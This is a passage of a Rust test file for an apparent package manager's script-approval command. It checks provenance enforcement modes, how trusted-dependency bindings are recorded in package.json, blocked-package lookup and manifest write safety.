use super::prelude::*;
use super::*;
use crate::build_state::{BUILD_STATE_VERSION, BlockedPackage, BuildState};
use crate::provenance_fetch::{EnforceMode, SkipPolicy, VerifyPolicy};
use lpm_workspace::TrustedDependencyBinding;
use std::ffi::OsString;
use std::fs;
use std::path::PathBuf;
use tempfile::tempdir;

// ── snapshot_for_binding_with_mode (rollout knob) ───

const TEST_SECURITY_AUTH_RESULT_ENV: &str = "LPM_TEST_SECURITY_AUTH_RESULT";
const TEST_SECURITY_DIR_ENV: &str = "LPM_SECURITY_DIR";
const TEST_SECURITY_SECRET_ENV: &str = "LPM_TEST_SECURITY_SECRET_HEX";
const TEST_SECURITY_SECRET: &str =
    "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";

/// A security backend for one test: a folder of its own, holding the
/// security store, the LPM home and an npm configuration that names no
/// registry and holds no credential, so an approval's requests go where the
/// test's client sends them and not where this machine's `.npmrc` would. The
/// environment that points approvals at it is restored, and the folder
/// removed, when the backend is dropped.
struct SecurityTestBackend {
    _env: crate::test_env::ScopedEnv,
    _folder: tempfile::TempDir,
}

impl SecurityTestBackend {
    fn new(adjust: impl FnOnce(&mut [(&'static str, Option<OsString>)])) -> Self {
        let folder = tempdir().expect("security backend tempdir");
        let npmrc = folder.path().join("empty.npmrc");
        fs::write(&npmrc, "").expect("write empty npmrc");
        let mut vars = [
            (
                "LPM_HOME",
                Some(folder.path().join("home").into_os_string()),
            ),
            (
                TEST_SECURITY_DIR_ENV,
                Some(folder.path().as_os_str().to_owned()),
            ),
            (TEST_SECURITY_SECRET_ENV, Some(TEST_SECURITY_SECRET.into())),
            (TEST_SECURITY_AUTH_RESULT_ENV, Some("approve".into())),
            ("NPM_CONFIG_USERCONFIG", Some(npmrc.as_os_str().to_owned())),
            ("NPM_CONFIG_GLOBALCONFIG", Some(npmrc.into_os_string())),
            ("LPM_NPM_ROUTE", Some("direct".into())),
        ];
        adjust(&mut vars);
        Self {
            _env: crate::test_env::ScopedEnv::update(vars),
            _folder: folder,
        }
    }
}

fn ensure_security_test_backend() -> SecurityTestBackend {
    SecurityTestBackend::new(|_| {})
}

fn scoped_lpm_home_with_security(path: &Path) -> SecurityTestBackend {
    SecurityTestBackend::new(|vars| {
        for (key, value) in vars {
            if *key == "LPM_HOME" {
                *value = Some(path.as_os_str().to_owned());
            }
        }
    })
}

/// A client whose registries refuse the connection, for an approval that
/// must not depend on what a registry answers.
fn unreachable_registry() -> lpm_registry::RegistryClient {
    lpm_registry::RegistryClient::new()
        .with_base_url("http://127.0.0.1:9")
        .with_npm_registry_url("http://127.0.0.1:9")
        .with_cache_dir(None)
}

fn direct_routes() -> lpm_registry::RouteTable {
    lpm_registry::RouteTable::from_mode_only(lpm_registry::RouteMode::Direct)
}

async fn run(
    project_dir: &Path,
    package: Option<&str>,
    yes: bool,
    list: bool,
    dry_run: bool,
    json_output: bool,
) -> Result<(), LpmError> {
    let registry = unreachable_registry();
    super::project::run(
        &registry,
        project_dir,
        package,
        None,
        yes,
        list,
        dry_run,
        json_output,
    )
    .await
}

/// The security test backend without its automatic approval, so a guarded
/// mutation asks for one.
fn security_test_backend_without_auto_approval() -> SecurityTestBackend {
    SecurityTestBackend::new(|vars| {
        for (key, value) in vars {
            if *key == TEST_SECURITY_AUTH_RESULT_ENV {
                *value = None;
            }
        }
    })
}

#[test]
fn ensure_security_test_backend_restores_auto_approval_env() {
    if !crate::test_env::alone_in_a_process(
        "commands::approve_scripts::tests::ensure_security_test_backend_restores_auto_approval_env",
    ) {
        return;
    }
    // SAFETY: this process runs only this test.
    unsafe {
        std::env::remove_var(TEST_SECURITY_AUTH_RESULT_ENV);
    }

    {
        let _security_backend = ensure_security_test_backend();
        assert_eq!(
            std::env::var(TEST_SECURITY_AUTH_RESULT_ENV).as_deref(),
            Ok("approve"),
        );
    }

    assert!(std::env::var_os(TEST_SECURITY_AUTH_RESULT_ENV).is_none());
}

#[test]
fn the_security_test_backend_removes_its_folder_when_it_ends() {
    let folder = {
        let _security_backend = ensure_security_test_backend();
        let folder = PathBuf::from(std::env::var_os(TEST_SECURITY_DIR_ENV).unwrap());
        assert!(folder.is_dir(), "{}", folder.display());
        folder
    };

    assert!(!folder.exists(), "{} was left behind", folder.display());
}

fn trusted_esbuild_binding() -> TrustedDependencies {
    let mut bindings = HashMap::new();
    bindings.insert(
        "esbuild@0.25.1".to_string(),
        lpm_workspace::TrustedDependencyBinding {
            integrity: Some("sha512-esbuild-integrity".to_string()),
            script_hash: Some("sha256-esbuild-hash".to_string()),
            ..Default::default()
        },
    );
    TrustedDependencies::Rich(bindings)
}

#[test]
fn reviewed_project_trust_write_records_managed_approval() {
    let _security_backend = ensure_security_test_backend();
    let dir = tempdir().unwrap();
    write_default_manifest(dir.path());
    let trusted = trusted_esbuild_binding();

    authorize_project_trust_write(dir.path(), &trusted, true, true).unwrap();

    crate::security_approval::ensure_project_trust_candidate_authorized(
        dir.path(),
        &trusted,
        true,
        crate::security_approval::ApprovalSource::ProjectConfig,
    )
    .unwrap();
}

#[test]
fn unreviewed_project_trust_write_still_requires_security_approval() {
    let _security_backend = security_test_backend_without_auto_approval();
    let dir = tempdir().unwrap();
    write_default_manifest(dir.path());
    let trusted = trusted_esbuild_binding();

    let err = authorize_project_trust_write(dir.path(), &trusted, true, false)
        .expect_err("unreviewed trust mutation must stay guarded");

    assert_eq!(err.error_code(), "security_approval_required");
}

fn verified_status() -> ProvenanceStatus {
    ProvenanceStatus::Verified(ProvenanceSnapshot {
        present: true,
        publisher: Some("github:axios/axios".into()),
        workflow_path: Some(".github/workflows/publish.yml".into()),
        workflow_ref: Some("refs/tags/v1.14.0".into()),
        attestation_cert_sha256: Some("sha256-leaf-aaa".into()),
    })
}

fn map_with(
    name: &str,
    version: &str,
    status: ProvenanceStatus,
) -> HashMap<(String, String), ProvenanceStatus> {
    let mut m = HashMap::new();
    m.insert((name.to_string(), version.to_string()), status);
    m
}

/// Verified bundles project identically under both modes — the
/// mode only gates the rejection arm.
#[test]
fn snapshot_for_binding_verified_projects_under_both_modes() {
    let map = map_with("axios", "1.14.0", verified_status());
    let deny = snapshot_for_binding_with_mode(&map, "axios", "1.14.0", EnforceMode::Deny)
        .expect("Verified must succeed under Deny");
    let warn = snapshot_for_binding_with_mode(&map, "axios", "1.14.0", EnforceMode::Warn)
        .expect("Verified must succeed under Warn");
    assert_eq!(deny, warn);
    assert!(deny.is_some());
}

fn artifact_status(
    status: ProvenanceStatus,
) -> HashMap<crate::provenance_fetch::ProvenanceArtifactKey, ProvenanceStatus> {
    HashMap::from([(("pkg".to_owned(), "1.0.0".to_owned(), None), status)])
}

#[test]
fn an_approval_is_refused_before_it_is_asked_for_when_its_commit_would_be() {
    use crate::provenance_fetch::AvailabilityMode::{BestEffort, Strict};
    let rejected = || ProvenanceStatus::VerificationRejected {
        reason: "DSSE signature mismatch".into(),
    };
    let refused = |status, mode, availability| {
        approval_refusal(
            &artifact_status(status),
            "pkg",
            "1.0.0",
            None,
            mode,
            availability,
        )
    };

    assert!(matches!(
        refused(ProvenanceStatus::Absent, EnforceMode::Deny, Strict),
        Some(LpmError::ProvenanceUnavailable(_))
    ));
    assert!(matches!(
        refused(
            ProvenanceStatus::TransportDegraded,
            EnforceMode::Deny,
            Strict
        ),
        Some(LpmError::ProvenanceUnavailable(_))
    ));
    assert!(matches!(
        refused(rejected(), EnforceMode::Deny, BestEffort),
        Some(LpmError::ProvenanceVerification(_))
    ));
    assert!(refused(ProvenanceStatus::Absent, EnforceMode::Deny, BestEffort).is_none());
    assert!(refused(rejected(), EnforceMode::Warn, BestEffort).is_none());
    assert!(refused(verified_status(), EnforceMode::Deny, Strict).is_none());
    assert!(
        approval_refusal(
            &HashMap::new(),
            "pkg",
            "1.0.0",
            None,
            EnforceMode::Deny,
            Strict
        )
        .is_none(),
        "a package no registry speaks for has no provenance to refuse"
    );
}

#[test]
fn every_refusal_before_the_prompt_matches_the_commit() {
    use crate::provenance_fetch::AvailabilityMode::{BestEffort, Strict};
    for status in [
        ProvenanceStatus::Absent,
        ProvenanceStatus::TransportDegraded,
        ProvenanceStatus::VerificationRejected {
            reason: "Rekor SET verification failed".into(),
        },
        verified_status(),
    ] {
        for mode in [EnforceMode::Deny, EnforceMode::Warn] {
            for availability in [BestEffort, Strict] {
                let map = artifact_status(status.clone());
                let early = approval_refusal(&map, "pkg", "1.0.0", None, mode, availability);
                let commit =
                    snapshot_for_artifact_binding(&map, "pkg", "1.0.0", None, mode, availability);
                assert_eq!(
                    early.is_some(),
                    commit.is_err(),
                    "{status:?} {mode:?} {availability:?}"
                );
            }
        }
    }
}

/// Under `Deny` (default production posture), a
/// `VerificationRejected` status returns
/// `Err(LpmError::ProvenanceVerification(_))` so the caller's
/// `?` short-circuits the approval. The prior trust binding (if
/// any) is preserved by the caller's read-modify-write NOT
/// executing.
#[test]
fn snapshot_for_binding_deny_refuses_on_verification_rejected() {
    let map = map_with(
        "axios",
        "1.14.1",
        ProvenanceStatus::VerificationRejected {
            reason: "DSSE signature mismatch".into(),
        },
    );
    let err = snapshot_for_binding_with_mode(&map, "axios", "1.14.1", EnforceMode::Deny)
        .expect_err("Deny mode must refuse on VerificationRejected");
    assert!(matches!(err, LpmError::ProvenanceVerification(_)));
    let msg = err.to_string();
    assert!(
        msg.contains("axios") && msg.contains("1.14.1"),
        "error must name the package + version, got: {msg}",
    );
    assert!(
        msg.contains("DSSE signature mismatch"),
        "underlying verifier reason must propagate, got: {msg}",
    );
}

/// Under `Warn` (rollout-window posture), a
/// `VerificationRejected` status returns `Ok(None)` so the
/// approval can proceed without a fresh verifier observation.
/// This is only one half of the warn-mode contract: the write
/// path then runs `approval_metadata_preserving_existing_provenance`
/// which substitutes the prior `provenance_at_approval` if one
/// exists, so a re-approval under Warn does NOT clear a
/// previously-verified snapshot. The preservation behavior is
/// pinned by
/// `approval_metadata_preserving_existing_provenance_preserves_prior_snapshot_on_none`
/// below; this test pins only the snapshot-projection seam.
#[test]
fn snapshot_for_binding_warn_returns_none_on_verification_rejected() {
    let map = map_with(
        "axios",
        "1.14.1",
        ProvenanceStatus::VerificationRejected {
            reason: "Rekor SET verification failed".into(),
        },
    );
    let result = snapshot_for_binding_with_mode(&map, "axios", "1.14.1", EnforceMode::Warn)
        .expect("Warn mode must allow the approval through");
    assert!(
        result.is_none(),
        "Warn mode records None (no verified identity) — the loud warn log is the operator contract",
    );
}

/// `Absent` and `TransportDegraded` are unchanged by the mode —
/// they're not attack signals, so the rollout knob doesn't gate
/// them.
#[test]
fn snapshot_for_binding_non_rejection_statuses_ignore_mode() {
    let absent_map = map_with("pkg", "1.0.0", ProvenanceStatus::Absent);
    let transport_map = map_with("pkg", "1.0.0", ProvenanceStatus::TransportDegraded);
    for mode in [EnforceMode::Deny, EnforceMode::Warn] {
        let absent = snapshot_for_binding_with_mode(&absent_map, "pkg", "1.0.0", mode)
            .expect("Absent must project under both modes");
        let snap = absent.expect("Absent projects to Some(present:false)");
        assert!(!snap.present);

        let transport = snapshot_for_binding_with_mode(&transport_map, "pkg", "1.0.0", mode)
            .expect("TransportDegraded must project under both modes");
        assert!(transport.is_none());
    }
}

/// A package missing from the batch map projects to `Ok(None)`
/// under both modes — same as the pre-rollout shape. The mode
/// only gates statuses that are present in the map.
#[test]
fn snapshot_for_binding_missing_pkg_projects_to_none_under_both_modes() {
    let map: HashMap<(String, String), ProvenanceStatus> = HashMap::new();
    for mode in [EnforceMode::Deny, EnforceMode::Warn] {
        let r = snapshot_for_binding_with_mode(&map, "pkg", "1.0.0", mode)
            .expect("missing pkg projects to Ok(None) regardless of mode");
        assert!(r.is_none());
    }
}

#[test]
fn approval_metadata_from_blocked_preserves_every_rich_binding_field() {
    let mut blocked = make_blocked("acme-widget", "1.0.0");
    blocked.behavioral_tags_hash = Some("sha256-behavioral-tags".into());
    blocked.behavioral_tags = Some(vec!["eval".into(), "network".into()]);
    let provenance = ProvenanceSnapshot {
        present: true,
        publisher: Some("github:acme/widget".into()),
        workflow_path: Some(".github/workflows/publish.yml".into()),
        workflow_ref: Some("refs/tags/v1.0.0".into()),
        attestation_cert_sha256: Some("sha256-leaf-cert".into()),
    };

    let metadata = approval_metadata_from_blocked(
        &blocked,
        Some("sha256-capability-set".into()),
        Some(provenance.clone()),
    );
    let mut trusted = TrustedDependencies::default();
    trusted.approve_with_metadata(&blocked.name, &blocked.version, metadata);

    assert_eq!(
        trusted.get_binding(&blocked.name, &blocked.version),
        Some(&TrustedDependencyBinding {
            integrity: blocked.integrity,
            script_hash: blocked.script_hash,
            provenance_at_approval: Some(provenance),
            behavioral_tags_hash: blocked.behavioral_tags_hash,
            behavioral_tags: blocked.behavioral_tags,
            capability_hash: Some("sha256-capability-set".into()),
        })
    );
}

/// Load-bearing warn-mode regression guard: when the snapshot
/// projection returns `None` (Warn + VerificationRejected, or
/// any TransportDegraded), an existing exact-version binding's
/// `provenance_at_approval` MUST be preserved rather than
/// overwritten. Re-approving the same version with a `None`
/// snapshot must not silently clear the prior verified identity
/// and disarm drift detection.
#[test]
fn approval_metadata_preserving_existing_provenance_preserves_prior_snapshot_on_none() {
    let prior_snap = ProvenanceSnapshot {
        present: true,
        publisher: Some("github:acme/widget".into()),
        workflow_path: Some(".github/workflows/publish.yml".into()),
        workflow_ref: Some("refs/tags/v1.0.0".into()),
        attestation_cert_sha256: Some("sha256-leaf-prior".into()),
    };
    let blocked = make_blocked("acme-widget", "1.0.0");
    let mut trusted = TrustedDependencies::default();
    trusted.approve_with_metadata(
        "acme-widget",
        "1.0.0",
        ApprovalMetadata {
            integrity: blocked.integrity.clone(),
            script_hash: blocked.script_hash.clone(),
            provenance_at_approval: Some(prior_snap),
            behavioral_tags_hash: None,
            behavioral_tags: None,
            capability_hash: None,
        },
    );

    let meta = approval_metadata_preserving_existing_provenance(&trusted, &blocked, None, None);
    let preserved = meta
        .provenance_at_approval
        .expect("preservation must substitute prior snapshot when incoming is None");
    assert_eq!(preserved.publisher.as_deref(), Some("github:acme/widget"));
    assert_eq!(
        preserved.attestation_cert_sha256.as_deref(),
        Some("sha256-leaf-prior"),
        "preserved snapshot must be the exact prior binding's snapshot, byte-for-byte",
    );
}

/// A fresh Verified observation always wins over the prior
/// snapshot. Without this assertion the preservation logic
/// could mask a legitimate identity change (publisher rotated,
/// workflow path moved) by sticking with the stale prior value.
#[test]
fn approval_metadata_preserving_existing_provenance_lets_fresh_verified_win() {
    let prior_snap = ProvenanceSnapshot {
        present: true,
        publisher: Some("github:acme/widget".into()),
        attestation_cert_sha256: Some("sha256-leaf-prior".into()),
        ..Default::default()
    };
    let mut trusted = TrustedDependencies::default();
    trusted.approve_with_metadata(
        "acme-widget",
        "1.0.0",
        ApprovalMetadata {
            provenance_at_approval: Some(prior_snap),
            ..Default::default()
        },
    );

    let new_snap = ProvenanceSnapshot {
        present: true,
        publisher: Some("github:acme/widget".into()),
        attestation_cert_sha256: Some("sha256-leaf-NEW".into()),
        ..Default::default()
    };
    let blocked = make_blocked("acme-widget", "1.0.0");
    let meta =
        approval_metadata_preserving_existing_provenance(&trusted, &blocked, None, Some(new_snap));
    assert_eq!(
        meta.provenance_at_approval
            .expect("incoming Some must pass through")
            .attestation_cert_sha256
            .as_deref(),
        Some("sha256-leaf-NEW"),
        "fresh Verified snapshot must replace the prior — preservation only fires on None",
    );
}

/// First-time approval (no prior binding) with a `None` incoming
/// snapshot still records `None` — there's nothing to preserve.
#[test]
fn approval_metadata_preserving_existing_provenance_passes_none_through_on_first_approval() {
    let trusted = TrustedDependencies::default();
    let blocked = make_blocked("first-time-pkg", "1.0.0");
    let meta = approval_metadata_preserving_existing_provenance(&trusted, &blocked, None, None);
    assert!(
        meta.provenance_at_approval.is_none(),
        "first-time approval with no prior binding has nothing to preserve",
    );
}

fn write_manifest(path: &Path, value: &serde_json::Value) {
    fs::write(path, serde_json::to_string_pretty(value).unwrap()).unwrap();
}

fn read_manifest(path: &Path) -> serde_json::Value {
    serde_json::from_str(&fs::read_to_string(path).unwrap()).unwrap()
}

fn make_blocked(name: &str, version: &str) -> BlockedPackage {
    BlockedPackage {
        name: name.to_string(),
        version: version.to_string(),
        integrity: Some(format!("sha512-{name}-integrity")),
        script_hash: Some(format!("sha256-{name}-hash")),
        phases_present: vec!["postinstall".to_string()],
        binding_drift: false,
        // fields default to None for these approve-scripts
        // tests; dedicated tier-aware tests land in+.
        static_tier: None,
        reach: None,
        provenance_at_capture: None,
        published_at: None,
        behavioral_tags_hash: None,
        behavioral_tags: None,
    }
}

/// helper: `make_blocked` + explicit tier.
/// Used by the `--yes` refusal tests below to construct state
/// that would be produced by a fresh install pipeline.
fn make_blocked_tiered(
    name: &str,
    version: &str,
    tier: lpm_security::triage::StaticTier,
) -> BlockedPackage {
    let mut b = make_blocked(name, version);
    b.static_tier = Some(tier);
    b.reach = Some(lpm_security::reach::ScriptReach::default());
    b
}

fn write_state(project_dir: &Path, blocked: Vec<BlockedPackage>) {
    let blocked = blocked
        .into_iter()
        .map(|mut package| {
            if package.static_tier.is_none() {
                package.static_tier = Some(lpm_security::triage::StaticTier::Green);
            }
            if package.reach.is_none() {
                package.reach = Some(lpm_security::reach::ScriptReach::default());
            }
            package
        })
        .collect();
    let state = BuildState {
        state_version: BUILD_STATE_VERSION,
        blocked_set_fingerprint: "sha256-test".to_string(),
        captured_at: "T00:00:00Z".to_string(),
        blocked_packages: blocked,
        authentication_tag: None,
        drift_ignore_override: None,
        pending_trusted_packages: Vec::new(),
    };
    lpm_cli_install::enable_test_overrides_for_cli_tests();
    crate::build_state::write_build_state(project_dir, &state).unwrap();
}

fn write_default_manifest(dir: &Path) {
    write_manifest(
        &dir.join("package.json"),
        &serde_json::json!({"name": "test", "version": "0.0.0"}),
    );
}

#[test]
fn malformed_trusted_dependencies_is_not_treated_as_an_empty_trust_list() {
    let manifest = serde_json::json!({
        "name": "test",
        "lpm": { "trustedDependencies": 42 }
    });

    let error = extract_trusted_dependencies(&manifest)
        .expect_err("malformed trustedDependencies must fail instead of defaulting to empty");
    assert!(error.to_string().contains("trustedDependencies"));
    assert_eq!(error.error_code(), "package_json");
}

#[tokio::test]
async fn approve_scripts_with_no_state_file_errors_with_install_first_message() {
    let _security_backend = security_test_backend_without_auto_approval();
    let dir = tempdir().unwrap();
    write_default_manifest(dir.path());
    // No state file written
    let err = run(dir.path(), None, false, true, false, true)
        .await
        .unwrap_err();
    let msg = err.to_string();
    assert!(msg.contains("lpm install"));
}

#[tokio::test]
async fn approve_scripts_with_no_package_json_errors() {
    let _security_backend = security_test_backend_without_auto_approval();
    let dir = tempdir().unwrap();
    // No package.json
    let err = run(dir.path(), None, false, true, false, true)
        .await
        .unwrap_err();
    let msg = err.to_string();
    assert!(msg.contains("package.json"));
}

#[tokio::test]
async fn approve_scripts_with_empty_blocked_set_succeeds_silently() {
    let _security_backend = security_test_backend_without_auto_approval();
    let dir = tempdir().unwrap();
    write_default_manifest(dir.path());
    write_state(dir.path(), vec![]);
    // --list mode with empty blocked set should succeed
    let result = run(dir.path(), None, false, true, false, true).await;
    assert!(result.is_ok());
}

#[tokio::test]
async fn empty_effective_set_does_not_build_baseline_or_fetch_provenance() {
    let sandbox = tempdir().unwrap();
    let home = sandbox.path().join("home");
    let project = sandbox.path().join("project");
    fs::create_dir_all(&project).unwrap();
    let _env = scoped_lpm_home_with_security(&home);
    write_default_manifest(&project);
    write_state(&project, vec![]);
    project::reset_baseline_index_build_count();
    crate::provenance_fetch::reset_provenance_batch_call_count();

    run(&project, None, false, true, false, true).await.unwrap();

    assert_eq!(project::baseline_index_build_count(), 0);
    assert_eq!(crate::provenance_fetch::provenance_batch_call_count(), 0);
}

#[tokio::test]
async fn yes_dry_run_does_not_build_baseline_or_fetch_provenance() {
    let sandbox = tempdir().unwrap();
    let home = sandbox.path().join("home");
    let project = sandbox.path().join("project");
    fs::create_dir_all(&project).unwrap();
    let _env = scoped_lpm_home_with_security(&home);
    write_default_manifest(&project);
    write_state(&project, vec![make_blocked("esbuild", "0.25.1")]);
    project::reset_baseline_index_build_count();
    crate::provenance_fetch::reset_provenance_batch_call_count();

    run(&project, None, true, false, true, true).await.unwrap();

    assert_eq!(project::baseline_index_build_count(), 0);
    assert_eq!(crate::provenance_fetch::provenance_batch_call_count(), 0);
}

#[tokio::test]
async fn noninteractive_named_dry_run_does_not_build_baseline_or_fetch_provenance() {
    let sandbox = tempdir().unwrap();
    let home = sandbox.path().join("home");
    let project = sandbox.path().join("project");
    fs::create_dir_all(&project).unwrap();
    let _env = scoped_lpm_home_with_security(&home);
    write_default_manifest(&project);
    write_state(&project, vec![make_blocked("esbuild", "0.25.1")]);
    project::reset_baseline_index_build_count();
    crate::provenance_fetch::reset_provenance_batch_call_count();

    run(&project, Some("esbuild"), false, false, true, true)
        .await
        .unwrap();

    assert_eq!(project::baseline_index_build_count(), 0);
    assert_eq!(crate::provenance_fetch::provenance_batch_call_count(), 0);
}

// ── --list mode ─────────────────────────────────────────────────

#[tokio::test]
async fn approve_scripts_list_does_not_mutate_package_json() {
    let _security_backend = security_test_backend_without_auto_approval();
    let dir = tempdir().unwrap();
    write_default_manifest(dir.path());
    write_state(dir.path(), vec![make_blocked("esbuild", "0.25.1")]);
    let before = fs::read_to_string(dir.path().join("package.json")).unwrap();
    run(dir.path(), None, false, true, false, true)
        .await
        .unwrap();
    let after = fs::read_to_string(dir.path().join("package.json")).unwrap();
    assert_eq!(before, after, "--list must NOT mutate package.json");
}

// ── --yes (bulk approve) ────────────────────────────────────────

#[tokio::test]
async fn approve_scripts_yes_approves_everything_and_writes_rich_form() {
    let _security_backend = ensure_security_test_backend();
    let dir = tempdir().unwrap();
    write_default_manifest(dir.path());
    write_state(
        dir.path(),
        vec![
            make_blocked("esbuild", "0.25.1"),
            make_blocked("sharp", "0.33.0"),
        ],
    );

    run(dir.path(), None, true, false, false, true)
        .await
        .unwrap();

    let after = read_manifest(&dir.path().join("package.json"));
    let td = &after["lpm"]["trustedDependencies"];
    assert!(td.is_object(), "must be Rich (object) form, got: {td}");
    let map = td.as_object().unwrap();
    assert!(map.contains_key("esbuild@0.25.1"));
    assert!(map.contains_key("sharp@0.33.0"));
    // Both bindings preserved
    assert_eq!(map["esbuild@0.25.1"]["scriptHash"], "sha256-esbuild-hash");
    assert_eq!(
        map["esbuild@0.25.1"]["integrity"],
        "sha512-esbuild-integrity"
    );
}

#[tokio::test]
async fn approve_scripts_yes_emits_warning_in_json_mode() {
    let _security_backend = ensure_security_test_backend();
    let dir = tempdir().unwrap();
    write_default_manifest(dir.path());
    write_state(dir.path(), vec![make_blocked("esbuild", "0.25.1")]);
    // Capturing stdout in nextest is tricky; instead just verify the
    // command succeeds and the manifest mutation lands. The warning
    // emission via tracing::warn is exercised by the integration path.
    run(dir.path(), None, true, false, false, true)
        .await
        .unwrap();
    let after = read_manifest(&dir.path().join("package.json"));
    assert!(after["lpm"]["trustedDependencies"]["esbuild@0.25.1"].is_object());
}

#[tokio::test]
async fn approve_scripts_yes_legacy_array_upgrades_to_rich() {
    let _security_backend = ensure_security_test_backend();
    let dir = tempdir().unwrap();
    write_manifest(
        &dir.path().join("package.json"),
        &serde_json::json!({
            "name": "test",
            "version": "0.0.0",
            "lpm": {
                "trustedDependencies": ["sharp"],
            },
        }),
    );
    write_state(dir.path(), vec![make_blocked("esbuild", "0.25.1")]);

    run(dir.path(), None, true, false, false, true)
        .await
        .unwrap();

    let after = read_manifest(&dir.path().join("package.json"));
    let td = &after["lpm"]["trustedDependencies"];
    assert!(td.is_object(), "legacy array must be upgraded to Rich");
    let map = td.as_object().unwrap();
    // New approval
    assert!(map.contains_key("esbuild@0.25.1"));
    // Legacy entry preserved as `<name>@*`
    assert!(map.contains_key("sharp@*"));
}

#[tokio::test]
async fn approve_scripts_yes_preserves_unrelated_manifest_fields() {
    let _security_backend = ensure_security_test_backend();
    let dir = tempdir().unwrap();
    write_manifest(
        &dir.path().join("package.json"),
        &serde_json::json!({
            "name": "test",
            "version": "1.2.3",
            "scripts": {"build": "tsc"},
            "dependencies": {"react": "^18.0.0"},
            "lpm": {"linker": "isolated"},
        }),
    );
    write_state(dir.path(), vec![make_blocked("esbuild", "0.25.1")]);

    run(dir.path(), None, true, false, false, true)
        .await
        .unwrap();

    let after = read_manifest(&dir.path().join("package.json"));
    assert_eq!(after["name"], "test");
    assert_eq!(after["version"], "1.2.3");
    assert_eq!(after["scripts"]["build"], "tsc");
    assert_eq!(after["dependencies"]["react"], "^18.0.0");
    // Existing lpm fields preserved
    assert_eq!(after["lpm"]["linker"], "isolated");
    // New trustedDependencies added
    assert!(after["lpm"]["trustedDependencies"].is_object());
}

// ── <pkg> argument ──────────────────────────────────────────────

#[tokio::test]
async fn approve_scripts_specific_package_by_name_approves_only_that_one() {
    let _security_backend = ensure_security_test_backend();
    let dir = tempdir().unwrap();
    write_default_manifest(dir.path());
    write_state(
        dir.path(),
        vec![
            make_blocked("esbuild", "0.25.1"),
            make_blocked("sharp", "0.33.0"),
        ],
    );

    // json_output=true so the confirm prompt is bypassed (auto-approve)
    run(dir.path(), Some("esbuild"), false, false, false, true)
        .await
        .unwrap();

    let after = read_manifest(&dir.path().join("package.json"));
    let map = after["lpm"]["trustedDependencies"]
        .as_object()
        .expect("must be Rich");
    assert!(
        map.contains_key("esbuild@0.25.1"),
        "esbuild must be approved"
    );
    assert!(
        !map.contains_key("sharp@0.33.0"),
        "sharp must NOT be approved (was not the target)"
    );
}

#[tokio::test]
async fn approve_scripts_specific_package_with_at_version_approves_only_that_one() {
    let _security_backend = ensure_security_test_backend();
    let dir = tempdir().unwrap();
    write_default_manifest(dir.path());
    write_state(dir.path(), vec![make_blocked("esbuild", "0.25.1")]);

    run(
        dir.path(),
        Some("esbuild@0.25.1"),
        false,
        false,
        false,
        true,
    )
    .await
    .unwrap();

    let after = read_manifest(&dir.path().join("package.json"));
    assert!(after["lpm"]["trustedDependencies"]["esbuild@0.25.1"].is_object());
}

#[tokio::test]
async fn approve_scripts_specific_package_not_in_blocked_set_errors() {
    let _security_backend = security_test_backend_without_auto_approval();
    let dir = tempdir().unwrap();
    write_default_manifest(dir.path());
    write_state(dir.path(), vec![make_blocked("esbuild", "0.25.1")]);

    let err = run(dir.path(), Some("not-installed"), false, false, false, true)
        .await
        .unwrap_err();
    assert!(err.to_string().contains("not in the blocked set"));
}

#[tokio::test]
async fn approve_scripts_unknown_package_errors_before_security_store_read() {
    let lpm_home = tempdir().unwrap();
    let _env = crate::test_env::ScopedEnv::set([
        ("LPM_HOME", lpm_home.path().as_os_str().to_owned()),
        (TEST_SECURITY_SECRET_ENV, "not-hex".into()),
        (TEST_SECURITY_AUTH_RESULT_ENV, "error".into()),
    ]);

    let dir = tempdir().unwrap();
    write_default_manifest(dir.path());
    write_state(dir.path(), vec![make_blocked("esbuild", "0.25.1")]);

    let err = run(dir.path(), Some("not-installed"), false, false, false, true)
        .await
        .unwrap_err();
    assert!(err.to_string().contains("not in the blocked set"));
}

#[tokio::test]
async fn find_blocked_by_arg_handles_scoped_names_with_at_in_scope() {
    // Sanity check: a scoped name `@scope/pkg` should match the bare-name
    // path, not be misparsed as `name@version` with empty name. The
    // helper checks `at > 0` to avoid the leading-`@` confusion.
    let blocked = vec![
        make_blocked("@scope/pkg", "1.0.0"),
        make_blocked("plain", "2.0.0"),
    ];
    let by_bare_scoped = find_blocked_by_arg(&blocked, "@scope/pkg");
    assert!(by_bare_scoped.is_some());
    assert_eq!(by_bare_scoped.unwrap().name, "@scope/pkg");

    let by_versioned_scoped = find_blocked_by_arg(&blocked, "@scope/pkg@1.0.0");
    assert!(by_versioned_scoped.is_some());

    let by_plain = find_blocked_by_arg(&blocked, "plain");
    assert_eq!(by_plain.unwrap().name, "plain");
}

#[test]
fn lookup_blocked_by_arg_selects_one_same_coordinate_artifact_by_integrity() {
    let mut first = make_blocked("native-addon", "1.0.0");
    first.integrity = Some("sha512-artifact-a".into());
    let mut second = make_blocked("native-addon", "1.0.0");
    second.integrity = Some("sha512-artifact-b".into());
    let blocked = vec![first, second];

    let hit = match lookup_blocked_by_arg(&blocked, "native-addon@1.0.0#sha512-artifact-b") {
        BlockedLookup::Match(blocked) => blocked,
        other => panic!("expected artifact-qualified selector to match, got {other:?}"),
    };
    assert_eq!(hit.integrity.as_deref(), Some("sha512-artifact-b"));
}

// ── Atomic write semantics ──────────────────────────────────────

#[tokio::test]
async fn approve_scripts_writes_atomic_via_temp_file_rename() {
    let _security_backend = ensure_security_test_backend();
    let dir = tempdir().unwrap();
    write_default_manifest(dir.path());
    write_state(dir.path(), vec![make_blocked("esbuild", "0.25.1")]);
    run(dir.path(), None, true, false, false, true)
        .await
        .unwrap();

    // After a successful run, the parent directory should NOT contain
    // any leftover `.tmp` artifacts.
    let entries = std::fs::read_dir(dir.path()).unwrap();
    for entry in entries.flatten() {
        let name = entry.file_name();
        let s = name.to_string_lossy();
        assert!(
            !s.ends_with(".tmp") && !s.contains(".package.json."),
            "tempfile leaked: {s}"
        );
    }
}

#[test]
fn write_back_refuses_to_overwrite_a_manifest_changed_after_review() {
    let dir = tempdir().unwrap();
    let path = dir.path().join("package.json");
    let original = serde_json::json!({"name": "test", "version": "1.0.0"});
    write_manifest(&path, &original);
    let reviewed_text = std::fs::read_to_string(&path).unwrap();

    let changed = serde_json::json!({
        "name": "test",
        "version": "1.0.0",
        "dependencies": {"left-pad": "1.3.0"}
    });
    write_manifest(&path, &changed);

    let mut reviewed = original;
    let mut trusted = TrustedDependencies::default();
    trusted.approve(
        "native-addon",
        "1.0.0",
        Some("sha512-native-addon-integrity".into()),
